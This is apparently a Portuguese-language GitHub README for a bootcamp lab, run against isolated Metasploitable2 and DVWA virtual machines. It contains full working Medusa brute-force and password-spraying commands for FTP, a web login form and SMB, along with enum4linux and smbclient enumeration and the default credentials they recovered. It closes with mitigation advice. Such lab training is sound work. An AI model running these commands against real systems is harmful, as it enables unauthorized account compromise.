# Kali + Medusa — Simulação de Ataques de Força Bruta (Laboratório)

**Autor:** Italo Artley  
**Data:** 30/09/2025 
**Repositório:** https://github.com/italoartley/kali-medusa-bruteforce-dvwa

---

## 🔎 Visão geral

Projeto prático desenvolvido como parte do bootcamp de cibersegurança — simulação de ataques de força bruta e password spraying utilizando **Kali Linux** e a ferramenta **Medusa** contra ambientes vulneráveis (**Metasploitable2** e **DVWA**). O objetivo é demonstrar o fluxo de auditoria: reconhecimento → enumeração → ataque controlado → documentação → recomendações de mitigação.

**Importante:** Todos os testes foram executados em ambiente controlado (VMs em VirtualBox) e têm finalidade exclusivamente educacional. Não execute testes similares em sistemas de produção ou sem autorização explícita.

---

## 🧰 Ambiente de testes

- Host: Máquina com VirtualBox
- VM atacante: **Kali Linux**
- VM alvo: **Metasploitable2** (+ **DVWA** hospedada na VM alvo)
- Topologia de rede: **host-only / rede interna** (isolada)
- Ferramentas principais: `nmap`, `medusa`, `enum4linux`, `smbclient`, `ftp`, `curl`

---

## 📝 Objetivo do Projeto

- Entender o funcionamento de ataques por força bruta em **FTP**, formulário web (**DVWA**) e **SMB**.
- Praticar técnicas de enumeração e **password spraying**.
- Registrar comandos, logs e evidências; propor recomendações de mitigação (lado defensivo).

---

## ⚙️ Comandos Executados & Análise Detalhada

> As wordlists usadas (`users.txt`, `pass.txt`, etc.) estão disponíveis na pasta `/wordlists`. As saídas dos comandos foram salvas em `/logs`.

### 1. Reconhecimento e Enumeração Inicial

**Objetivo:** Identificar o IP do alvo e os serviços ativos.
```bash
ping -c 4 192.168.176.128
nmap -sV -p 21,22,80,445,139 192.168.176.128
```
**Resultado:** O Nmap confirmou a presença dos seguintes serviços ativos e vulneráveis, que se tornaram os alvos primários para os testes: 
**FTP (21 - vsftpd 2.3.4)**, **SSH (22 - OpenSSH 4.7p1)**, **HTTP (80 - Apache 2.2.8)** e **SMB/NetBIOS (139/445 - Samba smbd 3.X - 4.X)**.

---

### 2. Wordlists de exemplo
```bash
echo -e "msfadmin\nuser\nservice" > wordlists/users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > wordlists/pass.txt
```
Análise: Estas wordlists simples foram usadas para testar a fraqueza de credenciais padrão.

### 3. Brute force FTP (Medusa)
```bash
medusa -h 192.168.176.128 -U wordlists/users.txt -P wordlists/pass.txt -M ftp -t 6 | tee logs/medusa_ftp_output.txt
```
Credencial Encontrada: msfadmin:msfadmin

### 4. Brute force formulário web (DVWA)
```bash
medusa -h 192.168.176.128 -U wordlists/users.txt -P wordlists/pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m FAIL:'Login failed' -t 6 | tee logs/medusa_dvwa_output.txt
```

Credencial Encontrada: admin:password
Validação: Acesso confirmado ao Painel de Controle do DVWA.

### 5. Password Spraying em SMB (Portas 139/445)
Objetivo: Combinar a enumeração de usuários do Samba com o ataque de password spraying (tentar uma única senha fraca em muitos usuários).

Passo 1: Enumeração
```bash
enum4linux -a 192.168.176.128 | tee logs/enum4_output.txt
```

Usuários enumerados: msfadmin, user, service (exemplo)
```bash
echo -e "msfadmin\nservice\nuser" > wordlists/smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > wordlists/senhas_spray.txt
```

# Passo 2: Password Spraying (Módulo smbnt)
```bash
medusa -h 192.168.176.128 -U wordlists/smb_users.txt -P wordlists/senhas_spray.txt -M smbnt -t 2 -T 50
```
Credencial Encontrada: msfadmin:msfadmin
Validação: Acesso e listagem de shares confirmados:

### 6. Verificar shares (smbclient)
```bash
smbclient -L //192.168.176.128 -U msfadmin
```
# senha: msfadmin

---

### 7. Recomendações de Mitigação
Com base nos testes, as seguintes medidas são essenciais para proteger os serviços:

| Vulnerabilidade | Recomendação de Defesa |
| :--- | :--- |
| **Força Bruta / Senhas Fracas** | Implementar políticas de senhas fortes (complexidade e comprimento mínimo) e forçar a troca periódica. |
| **Ausência de Bloqueio** | Implantar **Rate Limiting** ou **Account Lockout** (bloqueio de conta após 3-5 tentativas falhas) em todos os serviços (FTP, Web, SMB). |
| **Exposição de Serviços** | Desativar serviços desnecessários (ex: FTP ou SMB) ou restringir o acesso apenas a IPs autorizados (Firewall). |
| **DVWA (Web)** | Adicionar mecanismos anti-automação como **CAPTCHA** ou **MFA (Multi-Factor Authentication)** no login. |
| **Enumeração (SMB)** | Configurar o Samba para restringir a enumeração de usuários (consultar a documentação oficial para `restrict anonymous`). |
| **Monitoramento** | Utilizar um **IDS/IPS** e soluções de EDR para detectar e alertar sobre picos anormais de tentativas de login. |

### 8. Conclusão e Ética

Este projeto demonstrou como uma simples palavra-chave (como `msfadmin` ou `password`) em uma wordlist pode comprometer múltiplos serviços em uma rede. A experiência reforça a necessidade urgente de políticas robustas de segurança de senhas e a aplicação de mecanismos de defesa como **Account Lockout** e **MFA**.

Todos os testes foram realizados em ambiente controlado (laboratório isolado) e com fins estritamente educacionais. Testes de intrusão sem autorização formal são ilegais e não devem ser replicados em sistemas de produção.

---
### 9. 📚 Referências
* Kali Linux – Site Oficial
* Medusa Documentation
* Metasploitable2 / DVWA
* Nmap Manual
